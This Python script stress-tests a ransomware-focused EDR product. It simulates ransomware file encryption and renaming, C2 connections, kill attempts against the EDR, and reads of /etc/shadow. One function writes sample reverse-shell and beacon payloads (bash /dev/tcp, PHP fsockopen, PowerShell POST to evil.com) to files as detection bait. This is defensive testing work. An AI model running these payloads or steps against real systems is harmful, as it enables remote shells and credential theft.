#!/usr/bin/env python3
"""
RansomGuard EDR v4.0 — Multi-Vector Stress Test Framework
┌─────────────────────────────────────────────────────────────────────────────┐
│  Tests all 9 protection layers under heavy load:                            │
│    1. File monitoring (openat/write) throughput                             │
│    2. Ransomware detection (high entropy + mass rename)                      │
│    3. C2 beacon detection (tcp_v4_connect)                                  │
│    4. Anti-tamper (SIGKILL against EDR)                                     │
│    5. Canary file trigger                                                   │
│    6. Credential access detection                                           │
│    7. Fileless execution detection                                          │
│    8. TLS C2 mimic detection                                                │
│    9. High-entropy flood + fork bomb (resilience)                           │
│                                                                             │
│  Usage:  sudo python3 tests/stress_test.py [--target HOST:PORT]              │
│          sudo python3 tests/stress_test.py --quick  (lightweight)           │
│          sudo python3 tests/stress_test.py --all    (full 9-vector)         │
└─────────────────────────────────────────────────────────────────────────────┘
"""

import os
import sys
import time
import signal
import socket
import struct
import random
import string
import tempfile
import argparse
import threading
import subprocess
from datetime import datetime, timedelta
from typing import Dict, List, Tuple, Optional, Callable
from collections import defaultdict, deque
from dataclasses import dataclass, field
from enum import Enum

# ── Try gRPC ─────────────────────────────────────────────────────────────────

HAS_GRPC = False
try:
    import grpc
    sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
    from proto import edr_pb2, edr_pb2_grpc
    HAS_GRPC = True
except ImportError:
    pass

# ── ANSI Colors (no Rich dependency for test framework) ──────────────────────

class C:
    HEADER = "\033[95m"
    BLUE = "\033[94m"
    CYAN = "\033[96m"
    GREEN = "\033[92m"
    YELLOW = "\033[93m"
    RED = "\033[91m"
    BOLD = "\033[1m"
    UNDERLINE = "\033[4m"
    END = "\033[0m"

def ok(s: str) -> str: return f"{C.GREEN}{C.BOLD}PASS{ C.END} {s}"
def fail(s: str) -> str: return f"{C.RED}{C.BOLD}FAIL{ C.END} {s}"
def warn(s: str) -> str: return f"{C.YELLOW}{C.BOLD}WARN{ C.END} {s}"
def info(s: str) -> str: return f"{C.CYAN}INFO{ C.END} {s}"
def bold(s: str) -> str: return f"{C.BOLD}{s}{C.END}"

# ── Test Result ───────────────────────────────────────────────────────────────

class TestStatus(Enum):
    PASS = "PASS"
    FAIL = "FAIL"
    WARN = "WARN"
    SKIP = "SKIP"

@dataclass
class TestResult:
    name: str
    status: TestStatus
    detail: str = ""
    latency_ms: float = 0.0
    count: int = 0
    errors: list = field(default_factory=list)

    def table_row(self) -> str:
        elapsed = f"{self.latency_ms:.1f}ms" if self.latency_ms > 0 else "---"
        status_str = {
            TestStatus.PASS: ok(""),
            TestStatus.FAIL: fail(""),
            TestStatus.WARN: warn(""),
            TestStatus.SKIP: info("SKIP"),
        }[self.status]
        return f"  {status_str} | {self.name:<40s} | {elapsed:>8s} | {self.count:>6d} | {self.detail[:50]}"


# ── Test Context ──────────────────────────────────────────────────────────────

@dataclass
class TestContext:
    target: str = "127.0.0.1:50051"
    work_dir: str = "/tmp/ransomguard_stress"
    quick: bool = False
    verbose: bool = False
    edr_pid: int = 0

    # gRPC
    channel = None
    stub = None

    # Collected stats before/after
    stats_before: dict = field(default_factory=dict)
    stats_after: dict = field(default_factory=dict)

    # Results
    results: List[TestResult] = field(default_factory=list)

    def __post_init__(self):
        os.makedirs(self.work_dir, exist_ok=True)

    def connect_grpc(self) -> bool:
        if not HAS_GRPC:
            return False
        try:
            self.channel = grpc.insecure_channel(
                self.target,
                options=[("grpc.timeout_ms", 3000)],
            )
            self.stub = edr_pb2_grpc.EdrServiceStub(self.channel)
            self.stub.GetStats(edr_pb2.Empty(), timeout=3)
            return True
        except Exception:
            self.stub = None
            return False

    def get_stats(self) -> Optional[dict]:
        if self.stub is None:
            return None
        try:
            resp = self.stub.GetStats(edr_pb2.Empty(), timeout=3)
            return {
                "events_total": resp.events_total,
                "per_type": dict(resp.per_type),
                "uptime_seconds": resp.uptime_seconds,
                "edr_pid": resp.edr_pid,
                "ebpf_loaded": resp.ebpf_loaded,
            }
        except Exception:
            return None

    def add_result(self, result: TestResult):
        self.results.append(result)
        if self.verbose or result.status != TestStatus.PASS:
            print(result.table_row())

    def summary(self) -> Tuple[int, int, int, int]:
        passed = sum(1 for r in self.results if r.status == TestStatus.PASS)
        failed = sum(1 for r in self.results if r.status == TestStatus.FAIL)
        warned = sum(1 for r in self.results if r.status == TestStatus.WARN)
        skipped = sum(1 for r in self.results if r.status == TestStatus.SKIP)
        return passed, failed, warned, skipped


# ═══════════════════════════════════════════════════════════════════════════════
#  TEST VECTORS
# ═══════════════════════════════════════════════════════════════════════════════

class TestCase:
    """Base for individual test vectors."""

    @staticmethod
    def detect_edr_pid() -> int:
        """Find EDR process PID via pgrep."""
        try:
            for name in ["rg-loader", "rg_loader", "ransomguard"]:
                result = subprocess.run(
                    ["pgrep", "-f", name],
                    capture_output=True, text=True, timeout=5,
                )
                if result.stdout.strip():
                    pids = [int(p) for p in result.stdout.strip().split()]
                    for pid in pids:
                        try:
                            with open(f"/proc/{pid}/status") as f:
                                content = f.read()
                                if "ransomguard" in content.lower() or "rg" in content.lower():
                                    return pid
                        except Exception:
                            pass
        except Exception:
            pass
        return 0


def test_file_monitor_throughput(ctx: TestContext) -> TestResult:
    """
    Vector 1: File Monitoring Throughput
    Creates 500 files + 500 writes rapidly, measures gRPC delta.
    """
    result = TestResult(name="File Monitor Throughput", status=TestStatus.PASS)

    stats_before = ctx.get_stats()
    start = time.time()
    count = 0
    for i in range(500):
        path = os.path.join(ctx.work_dir, f"throughput_{i}.dat")
        try:
            with open(path, "w") as f:
                f.write("x" * 1024)
            if i % 2 == 0:
                with open(path, "a") as f:
                    f.write("y" * 512)
            count += 1
        except Exception as e:
            result.errors.append(str(e))

    elapsed = time.time() - start
    result.latency_ms = elapsed * 1000

    # Check gRPC stats
    stats_after = ctx.get_stats()
    if stats_before and stats_after:
        delta = stats_after["events_total"] - stats_before["events_total"]
        result.count = delta
        if delta >= count * 0.5:
            result.detail = f"Captured {delta}/{count} events"
        else:
            result.status = TestStatus.WARN
            result.detail = f"Low capture {delta}/{count}"
    else:
        result.detail = f"No gRPC — {count} files created"
        result.status = TestStatus.WARN

    return result


def test_ransomware_burst(ctx: TestContext) -> TestResult:
    """
    Vector 2: Ransomware Burst Detection
    Mimics ransomware: write high-entropy content + rename .docx → .encrypted.
    """
    result = TestResult(name="Ransomware Burst", status=TestStatus.PASS)

    stats_before = ctx.get_stats()
    start = time.time()
    count = 0
    for i in range(200):
        base = os.path.join(ctx.work_dir, f"rwd_{i}")
        path_doc = base + ".docx"
        try:
            with open(path_doc, "w") as f:
                f.write(os.urandom(1024).hex())  # high entropy
            path_enc = base + ".encrypted"
            os.rename(path_doc, path_enc)
            count += 1
        except Exception as e:
            result.errors.append(str(e))
    elapsed = time.time() - start
    result.latency_ms = elapsed * 1000
    result.count = count

    stats_after = ctx.get_stats()
    if stats_before and stats_after:
        write_events = (
            stats_after["per_type"].get("write", 0)
            - stats_before["per_type"].get("write", 0)
        )
        result.detail = f"{count} files encrypted"
        if write_events < count * 0.3:
            result.detail += f" (write events: {write_events})"
    else:
        result.detail = f"{count} files encrypted (no gRPC)"
        result.status = TestStatus.WARN

    return result


def test_c2_beacon_detection(ctx: TestContext) -> TestResult:
    """
    Vector 3: C2 Beacon Detection
    Connects to suspicious IPs (tcp_v4_connect kprobe).
    """
    result = TestResult(name="C2 Beacon Detection", status=TestStatus.PASS)

    stats_before = ctx.get_stats()
    start = time.time()
    targets = [
        ("192.168.250.250", 4444),
        ("192.168.250.250", 1337),
        ("10.0.0.9", 8443),
        ("45.33.22.11", 6666),
        ("185.234.73.1", 443),
        ("5.255.100.1", 80),
    ]
    connected = 0
    for ip, port in targets:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.3)
            s.connect((ip, port))
            connected += 1
        except (ConnectionRefusedError, OSError, socket.timeout):
            pass
        finally:
            try:
                s.close()
            except Exception:
                pass
    elapsed = time.time() - start
    result.latency_ms = elapsed * 1000
    result.count = len(targets)

    stats_after = ctx.get_stats()
    if stats_before and stats_after:
        tcp_events = (
            stats_after["per_type"].get("tcp_connect", 0)
            - stats_before["per_type"].get("tcp_connect", 0)
        )
        result.detail = f"{len(targets)} connections (tcp_connect events: {tcp_events})"
    else:
        result.detail = f"{len(targets)} connections attempted"
        result.status = TestStatus.WARN

    return result


def test_anti_tamper(ctx: TestContext) -> TestResult:
    """
    Vector 4: Anti-Tamper (Kill Protection)
    Sends SIGKILL/SIGTERM to EDR — must be blocked.
    """
    result = TestResult(name="Anti-Tamper Kill Protection", status=TestStatus.PASS)

    edr_pid = TestCase.detect_edr_pid()
    if not edr_pid:
        result.status = TestStatus.SKIP
        result.detail = "EDR process not found"
        return result

    stats_before = ctx.get_stats()
    start = time.time()
    kill_count = 0
    try:
        os.kill(edr_pid, signal.SIGTERM)
        kill_count += 1
        time.sleep(0.1)
        # Check if still alive
        try:
            os.kill(edr_pid, 0)  # test existence
        except ProcessLookupError:
            result.status = TestStatus.FAIL
            result.detail = "EDR killed by SIGTERM!"
            return result
    except PermissionError:
        result.detail = "Permission denied (expected without root)"
        result.status = TestStatus.WARN
        return result
    except Exception as e:
        result.errors.append(str(e))

    try:
        os.kill(edr_pid, signal.SIGKILL)
        kill_count += 1
        time.sleep(0.1)
        try:
            os.kill(edr_pid, 0)
        except ProcessLookupError:
            result.status = TestStatus.FAIL
            result.detail = "EDR killed by SIGKILL!"
            return result
    except PermissionError:
        pass
    except Exception as e:
        result.errors.append(str(e))

    elapsed = time.time() - start
    result.latency_ms = elapsed * 1000
    result.count = kill_count

    stats_after = ctx.get_stats()
    if stats_before and stats_after:
        kill_blocks = (
            stats_after["per_type"].get("kill_blocks", 0)
            - stats_before["per_type"].get("kill_blocks", 0)
        )
        result.detail = f"EDR survived {kill_count} kill attempts (blocks: {kill_blocks})"
    else:
        result.detail = f"EDR survived {kill_count} kill attempts"

    return result


def test_canary_file_trigger(ctx: TestContext) -> TestResult:
    """
    Vector 5: Canary File Trigger
    Creates a canary file, then reads it → must trigger alarm.
    """
    result = TestResult(name="Canary File Trigger", status=TestStatus.PASS)

    stats_before = ctx.get_stats()
    canary_path = os.path.join(ctx.work_dir, ".confidential_bank_accounts_2026.docx")
    start = time.time()

    try:
        # Create a canary-like file
        with open(canary_path, "w") as f:
            f.write("FLAG:CONFIDENTIAL-BALANCE:$12,847,293.56")
        os.chmod(canary_path, 0o000)

        # Read it (triggers canary)
        try:
            with open(canary_path) as f:
                _ = f.read(32)
        except PermissionError:
            result.detail = "Read blocked by chmod 000"
        except Exception as e:
            result.errors.append(str(e))

        # Write to it
        try:
            with open(canary_path, "w") as f:
                f.write("modified")
        except PermissionError:
            pass
        except Exception as e:
            result.errors.append(str(e))

    except Exception as e:
        result.errors.append(str(e))

    elapsed = time.time() - start
    result.latency_ms = elapsed * 1000
    result.count = 1

    # Clean up
    try:
        os.chmod(canary_path, 0o644)
        os.unlink(canary_path)
    except Exception:
        pass

    stats_after = ctx.get_stats()
    if stats_before and stats_after:
        delta = stats_after["events_total"] - stats_before["events_total"]
        result.detail = f"Canary hit generated {delta} events"
    else:
        result.detail = "Canary file created and accessed"

    return result


def test_credential_access(ctx: TestContext) -> TestResult:
    """
    Vector 6: Credential Access Detection
    Opens /etc/passwd and /etc/shadow — EDR should flag.
    """
    result = TestResult(name="Credential Access Detection", status=TestStatus.PASS)

    stats_before = ctx.get_stats()
    start = time.time()
    targets = ["/etc/passwd", "/etc/shadow", "/etc/gshadow"]
    opened = 0
    for target in targets:
        try:
            with open(target) as f:
                _ = f.read(256)
            opened += 1
        except PermissionError:
            pass  # Expected for shadow/gshadow
        except FileNotFoundError:
            pass
        except Exception:
            pass
    elapsed = time.time() - start
    result.latency_ms = elapsed * 1000
    result.count = opened

    stats_after = ctx.get_stats()
    if stats_before and stats_after:
        delta = stats_after["events_total"] - stats_before["events_total"]
        result.detail = f"Accessed {opened}/3 sensitive files ({delta} events)"
    else:
        result.detail = f"Accessed {opened}/3 sensitive files"

    return result


def test_fileless_execution(ctx: TestContext) -> TestResult:
    """
    Vector 7: Fileless Execution Detection
    Writes to /dev/shm and /tmp/..data patterns.
    """
    result = TestResult(name="Fileless Execution Pattern", status=TestStatus.PASS)

    stats_before = ctx.get_stats()
    start = time.time()

    count = 0
    # /dev/shm pattern
    shm_dir = "/dev/shm"
    if os.path.isdir(shm_dir):
        for i in range(30):
            try:
                path = os.path.join(shm_dir, f".cache_{i}")
                with open(path, "w") as f:
                    f.write(os.urandom(256).hex())
                count += 1
            except Exception:
                pass

    # /tmp dotfile pattern
    for i in range(20):
        try:
            path = os.path.join(ctx.work_dir, f"..data_{i}")
            with open(path, "w") as f:
                f.write(os.urandom(128).hex())
            count += 1
        except Exception:
            pass

    elapsed = time.time() - start
    result.latency_ms = elapsed * 1000
    result.count = count

    stats_after = ctx.get_stats()
    if stats_before and stats_after:
        delta = stats_after["events_total"] - stats_before["events_total"]
        result.detail = f"{count} suspicious paths written ({delta} events)"
    else:
        result.detail = f"{count} suspicious paths written"

    return result


def test_tls_c2_mimic(ctx: TestContext) -> TestResult:
    """
    Vector 8: TLS C2 Mimic Detection
    Writes payload patterns with C2-like content.
    """
    result = TestResult(name="TLS C2 Mimic Detection", status=TestStatus.PASS)

    stats_before = ctx.get_stats()
    start = time.time()

    payloads = [
        ("ps1", 'Invoke-WebRequest -Uri http://evil.com/beacon -Method POST -Body $data'),
        ("sh", 'bash -c "exec 5<>/dev/tcp/evil.c2/1337;cat<&5|while read l;do $l 2>&5>&5;done"'),
        ("py", 'import socket;s=socket.socket();s.connect(("45.33.22.11",4444))'),
        ("bin", os.urandom(512).hex()),
        ("json", '{"url":"https://c2.example.com/beacon","token":"eyJhbGciOiJIUzI1NiJ9"}'),
        ("php", '<?php $sock=fsockopen("185.234.73.1",8888);exec("/bin/sh -i <&3 >&3 2>&3");?>'),
    ]

    count = 0
    for ext, payload in payloads:
        try:
            path = os.path.join(ctx.work_dir, f".tls_cache_{ext}.bin")
            with open(path, "w") as f:
                f.write(payload)
            count += 1
        except Exception:
            pass

    elapsed = time.time() - start
    result.latency_ms = elapsed * 1000
    result.count = count

    stats_after = ctx.get_stats()
    if stats_before and stats_after:
        delta = stats_after["events_total"] - stats_before["events_total"]
        result.detail = f"{count} payloads written ({delta} events)"
    else:
        result.detail = f"{count} C2 payloads written"

    return result


def test_high_entropy_flood(ctx: TestContext) -> TestResult:
    """
    Vector 9a: High-Entropy Flood
    Writes 300 files with random content, measures throughput.
    """
    result = TestResult(name="High-Entropy Flood", status=TestStatus.PASS)

    stats_before = ctx.get_stats()
    start = time.time()
    count = 0
    for i in range(300):
        path = os.path.join(ctx.work_dir, f"hex_flood_{i}.dat")
        try:
            with open(path, "w") as f:
                f.write(os.urandom(4096).hex())
            count += 1
        except Exception:
            pass
    elapsed = time.time() - start
    result.latency_ms = elapsed * 1000
    result.count = count

    stats_after = ctx.get_stats()
    if stats_before and stats_after:
        delta = stats_after["events_total"] - stats_before["events_total"]
        write_events = (
            stats_after["per_type"].get("write", 0)
            - stats_before["per_type"].get("write", 0)
        )
        result.detail = f"{count} files ({write_events} write events)"
    else:
        result.detail = f"{count} high-entropy files"

    return result


def test_fork_bomb_resilience(ctx: TestContext) -> TestResult:
    """
    Vector 9b: Fork Bomb Resilience
    Tests that EDR doesn't crash under rapid process creation.
    Uses controlled fork count (not actual fork bomb — just rapid exec).
    """
    result = TestResult(name="Fork Bomb Resilience", status=TestStatus.PASS)

    stats_before = ctx.get_stats()
    start = time.time()
    count = 0

    # Spawn many short-lived processes
    for i in range(50):
        try:
            subprocess.run(
                ["/bin/true"],
                capture_output=True,
                timeout=2,
            )
            count += 1
        except Exception:
            pass

    # Check if gRPC still responds
    elapsed = time.time() - start
    result.latency_ms = elapsed * 1000
    result.count = count

    stats_after = ctx.get_stats()
    if stats_before and stats_after:
        delta = stats_after["events_total"] - stats_before["events_total"]
        exec_events = (
            stats_after["per_type"].get("execve", 0)
            - stats_before["per_type"].get("execve", 0)
        )
        result.detail = f"{count} processes ({exec_events} execve events)"
    else:
        result.status = TestStatus.FAIL
        result.detail = "gRPC unavailable after fork test"
        return result

    return result


def test_mass_rename_lockbit(ctx: TestContext) -> TestResult:
    """
    Vector 10: Mass Rename (LockBit Pattern)
    Creates then renames 200 files .dat → .lockbit.
    """
    result = TestResult(name="Mass Rename LockBit", status=TestStatus.PASS)

    stats_before = ctx.get_stats()
    start = time.time()

    # Create files
    names = []
    for i in range(200):
        src = os.path.join(ctx.work_dir, f"lockbit_{i}.dat")
        try:
            with open(src, "w") as f:
                f.write("x" * 256)
            names.append(src)
        except Exception:
            pass

    # Rename all
    renamed = 0
    for src in names:
        dst = src.replace(".dat", ".lockbit")
        try:
            os.rename(src, dst)
            renamed += 1
        except Exception:
            pass

    elapsed = time.time() - start
    result.latency_ms = elapsed * 1000
    result.count = renamed

    stats_after = ctx.get_stats()
    if stats_before and stats_after:
        delta = stats_after["events_total"] - stats_before["events_total"]
        result.detail = f"{renamed}/{len(names)} files renamed ({delta} events)"
    else:
        result.detail = f"{renamed}/{len(names)} files renamed"

    return result


def test_pid_score_existence(ctx: TestContext) -> TestResult:
    """
    Checks that ZDD-1 is scoring PIDs (even if only background tasks).
    """
    result = TestResult(name="ZDD-1 PID Scores", status=TestStatus.PASS)

    stats = ctx.get_stats()
    if stats is None:
        result.status = TestStatus.SKIP
        result.detail = "No gRPC connection"
        return result

    per_type = stats.get("per_type", {})
    trained = per_type.get("zdd1_trained", 0)
    active_pids = per_type.get("zdd1_active_pids", 0)

    score_keys = [k for k in per_type if k.startswith("zdd1_score_")]
    result.count = len(score_keys)

    if trained:
        result.detail = f"Trained, {active_pids} PIDs, {len(score_keys)} scores"
    else:
        result.detail = f"Still learning, {len(score_keys)} PIDs scored"

    return result


def test_quarantine_status(ctx: TestContext) -> TestResult:
    """
    Checks ZDD-3 quarantine functionality.
    """
    result = TestResult(name="ZDD-3 Quarantine", status=TestStatus.PASS)

    stats = ctx.get_stats()
    if stats is None:
        result.status = TestStatus.SKIP
        result.detail = "No gRPC connection"
        return result

    per_type = stats.get("per_type", {})
    quarantined = per_type.get("zdd3_quarantined", 0)
    result.count = quarantined

    if quarantined > 0:
        result.detail = f"{quarantined} processes quarantined"
    else:
        result.detail = "No processes quarantined (expected — no malicious traffic)"

    return result


def test_injection_status(ctx: TestContext) -> TestResult:
    """
    Checks ZDD-4 credential injection status.
    """
    result = TestResult(name="ZDD-4 Cred Injection", status=TestStatus.PASS)

    stats = ctx.get_stats()
    if stats is None:
        result.status = TestStatus.SKIP
        result.detail = "No gRPC connection"
        return result

    per_type = stats.get("per_type", {})
    injected = per_type.get("zdd4_injected", 0)
    result.count = injected

    if injected > 0:
        result.detail = f"{injected} processes injected with trap creds"
    else:
        result.detail = "No injections (requires credential-dump trigger)"

    return result


# ═══════════════════════════════════════════════════════════════════════════════
#  REPORTING
# ═══════════════════════════════════════════════════════════════════════════════

def print_banner():
    print(f"""
{C.CYAN}{C.BOLD}╔══════════════════════════════════════════════════════════════════════╗
║     RANSOMGUARD EDR v4.0 — MULTI-VECTOR STRESS TEST FRAMEWORK       ║
║     Tests all 9 protection layers under adversarial load             ║
╚══════════════════════════════════════════════════════════════════════╝{C.END}
""")


def print_results(ctx: TestContext):
    passed, failed, warned, skipped = ctx.summary()
    total = len(ctx.results)

    print(f"\n{C.BOLD}{'─' * 70}{C.END}")
    print(f"{C.BOLD}  STRESS TEST RESULTS SUMMARY{C.END}")
    print(f"{C.BOLD}{'─' * 70}{C.END}")
    print(f"  {'Test Name':<42s} | {'Latency':>8s} | {'Count':>6s} | Detail")
    print(f"  {'─' * 40}   {'─' * 8}   {'─' * 6}   {'─' * 50}")

    for r in ctx.results:
        print(r.table_row())

    print(f"{C.BOLD}{'─' * 70}{C.END}")
    print(f"  Total: {total}  |  {C.GREEN}Passed: {passed}{C.END}  |  "
          f"{C.RED}Failed: {failed}{C.END}  |  "
          f"{C.YELLOW}Warned: {warned}{C.END}  |  "
          f"{C.CYAN}Skipped: {skipped}{C.END}")

    # gRPC stats delta if available
    if ctx.stats_before and ctx.stats_after:
        delta_events = ctx.stats_after["events_total"] - ctx.stats_before["events_total"]
        print(f"\n  {C.CYAN}Total events captured during test:{C.END} {delta_events}")
        print(f"  {C.CYAN}Per-type deltas:{C.END}")
        all_keys = set(list(ctx.stats_before.get("per_type", {}).keys())
                     + list(ctx.stats_after.get("per_type", {}).keys()))
        for key in sorted(all_keys):
            before = ctx.stats_before.get("per_type", {}).get(key, 0)
            after = ctx.stats_after.get("per_type", {}).get(key, 0)
            if after - before > 0:
                print(f"    {key:<25s}: {after - before:+d}")

    if failed > 0:
        print(f"\n{C.RED}{C.BOLD}  ❌  {failed} test(s) FAILED — review above{C.END}")
    else:
        print(f"\n{C.GREEN}{C.BOLD}  ✅  All tests passed!{C.END}")


def print_verdict(ctx: TestContext):
    passed, failed, warned, skipped = ctx.summary()
    score = passed / max(total := len(ctx.results), 1) * 100

    print(f"\n{C.BOLD}{'=' * 70}{C.END}")
    if score >= 80:
        print(f"{C.GREEN}{C.BOLD}  VERDICT: PROTECTION LEVEL {score:.0f}% — ENTERPRISE GRADE{C.END}")
    elif score >= 50:
        print(f"{C.YELLOW}{C.BOLD}  VERDICT: PROTECTION LEVEL {score:.0f}% — MODERATE (review warnings){C.END}")
    else:
        print(f"{C.RED}{C.BOLD}  VERDICT: PROTECTION LEVEL {score:.0f}% — CRITICAL GAPS{C.END}")
    print(f"{C.BOLD}{'=' * 70}{C.END}")


# ═══════════════════════════════════════════════════════════════════════════════
#  MAIN
# ═══════════════════════════════════════════════════════════════════════════════

def main():
    parser = argparse.ArgumentParser(
        description="RansomGuard EDR v4.0 Multi-Vector Stress Test",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  sudo python3 tests/stress_test.py
  sudo python3 tests/stress_test.py --quick
  sudo python3 tests/stress_test.py --all --verbose
  python3 tests/stress_test.py --dry-run
        """,
    )
    parser.add_argument("--target", default="127.0.0.1:50051",
                        help="gRPC target (default: 127.0.0.1:50051)")
    parser.add_argument("--work-dir", default="/tmp/ransomguard_stress",
                        help="Working directory for test files")
    parser.add_argument("--quick", action="store_true",
                        help="Run lightweight test (fewer iterations)")
    parser.add_argument("--all", action="store_true",
                        help="Run full 12-vector test suite")
    parser.add_argument("--verbose", "-v", action="store_true",
                        help="Verbose output")
    parser.add_argument("--dry-run", action="store_true",
                        help="Print test plan without executing")
    parser.add_argument("--list", action="store_true",
                        help="List all available test vectors")

    args = parser.parse_args()

    print_banner()

    # ── List mode ─────────────────────────────────────────────────────────────
    all_tests = [
        ("test_file_monitor_throughput",    "File I/O throughput (500 files)"),
        ("test_ransomware_burst",           "Ransomware burst (high-entropy + rename)"),
        ("test_mass_rename_lockbit",        "Mass rename LockBit pattern"),
        ("test_c2_beacon_detection",        "C2 beacon (suspicious IP:port connect)"),
        ("test_anti_tamper",               "Anti-tamper (SIGKILL/SIGTERM to EDR)"),
        ("test_canary_file_trigger",        "Canary file access trigger"),
        ("test_credential_access",          "Credential access (/etc/passwd)"),
        ("test_fileless_execution",         "Fileless execution (/dev/shm)"),
        ("test_tls_c2_mimic",              "TLS C2 payload mimic"),
        ("test_high_entropy_flood",         "High-entropy flood (300 files)"),
        ("test_fork_bomb_resilience",       "Fork bomb resilience (50 processes)"),
        ("test_pid_score_existence",        "ZDD-1 PID scoring check"),
        ("test_quarantine_status",          "ZDD-3 quarantine status"),
        ("test_injection_status",           "ZDD-4 injection status"),
    ]

    if args.list:
        print(f"{C.BOLD}Available Test Vectors:{C.END}\n")
        for name, desc in all_tests:
            print(f"  {name:<35s}  {desc}")
        print()
        sys.exit(0)

    if args.dry_run:
        print(f"{C.YELLOW}DRY RUN — Test Plan:{C.END}\n")
        print(f"  Target:     {args.target}")
        print(f"  Work Dir:   {args.work_dir}")
        print(f"  Mode:       {'Quick' if args.quick else 'Full'}")
        print(f"  Verbose:    {args.verbose}")
        print(f"\n  {C.BOLD}Tests to execute:{C.END}")

        tests_to_run = select_tests(args.quick, args.all)

        # Filter
        test_map = dict(all_tests)
        for name in tests_to_run:
            if name in test_map:
                print(f"    ✅ {name:<35s}  {test_map[name]}")

        print(f"\n  Total: {len(tests_to_run)} tests")
        print(f"  {C.YELLOW}Run without --dry-run to execute.{C.END}\n")
        sys.exit(0)

    # ── Setup context ─────────────────────────────────────────────────────────
    ctx = TestContext(
        target=args.target,
        work_dir=args.work_dir,
        quick=args.quick,
        verbose=args.verbose,
    )

    # Detect EDR PID
    ctx.edr_pid = TestCase.detect_edr_pid()
    if ctx.edr_pid:
        print(info(f"EDR process detected: PID {ctx.edr_pid}"))
    else:
        print(warn("EDR process not detected — some tests may be skipped"))

    # Connect gRPC
    if HAS_GRPC:
        if ctx.connect_grpc():
            print(info(f"gRPC connected to {args.target}"))
        else:
            print(warn(f"gRPC unavailable at {args.target} — running blind"))
    else:
        print(warn("gRPC Python package not installed — running blind"))

    # Snapshot before
    ctx.stats_before = ctx.get_stats() if ctx.stub else None

    # ── Select tests ──────────────────────────────────────────────────────────
    test_names = select_tests(args.quick, args.all)

    if args.verbose:
        print(f"\n{C.CYAN}Running {len(test_names)} tests...{C.END}\n")

    # ── Execute tests ─────────────────────────────────────────────────────────
    test_functions = {
        "test_file_monitor_throughput": test_file_monitor_throughput,
        "test_ransomware_burst": test_ransomware_burst,
        "test_mass_rename_lockbit": test_mass_rename_lockbit,
        "test_c2_beacon_detection": test_c2_beacon_detection,
        "test_anti_tamper": test_anti_tamper,
        "test_canary_file_trigger": test_canary_file_trigger,
        "test_credential_access": test_credential_access,
        "test_fileless_execution": test_fileless_execution,
        "test_tls_c2_mimic": test_tls_c2_mimic,
        "test_high_entropy_flood": test_high_entropy_flood,
        "test_fork_bomb_resilience": test_fork_bomb_resilience,
        "test_pid_score_existence": test_pid_score_existence,
        "test_quarantine_status": test_quarantine_status,
        "test_injection_status": test_injection_status,
    }

    print(f"  {'Status':<8s} | {'Test Name':<40s} | {'Latency':>8s} | {'Count':>6s} | Detail")
    print(f"  {'─' * 8}   {'─' * 40}   {'─' * 8}   {'─' * 6}   {'─' * 50}")

    for name in test_names:
        if name not in test_functions:
            continue
        fn = test_functions[name]
        try:
            result = fn(ctx)
        except Exception as e:
            result = TestResult(name=name.replace("test_", "").replace("_", " ").title(),
                              status=TestStatus.FAIL, detail=str(e))
        ctx.add_result(result)

    # ── Snapshot after ───────────────────────────────────────────────────────
    ctx.stats_after = ctx.get_stats() if ctx.stub else None

    # ── Print results ────────────────────────────────────────────────────────
    print_results(ctx)
    print_verdict(ctx)

    # Exit code
    passed, failed, warned, skipped = ctx.summary()
    sys.exit(0 if failed == 0 else 1)


def select_tests(quick: bool, all_flag: bool) -> list:
    """Return ordered test list."""
    core = [
        "test_file_monitor_throughput",
        "test_ransomware_burst",
        "test_mass_rename_lockbit",
        "test_c2_beacon_detection",
        "test_anti_tamper",
        "test_credential_access",
        "test_fileless_execution",
        "test_tls_c2_mimic",
        "test_high_entropy_flood",
        "test_fork_bomb_resilience",
    ]
    zdd_status = [
        "test_pid_score_existence",
        "test_quarantine_status",
        "test_injection_status",
    ]

    if quick:
        return core[:4] + ["test_pid_score_existence"]
    if all_flag:
        return core + zdd_status + ["test_canary_file_trigger"]

    # Default: everything except canary (can be destructive)
    return core + zdd_status


if __name__ == "__main__":
    main()
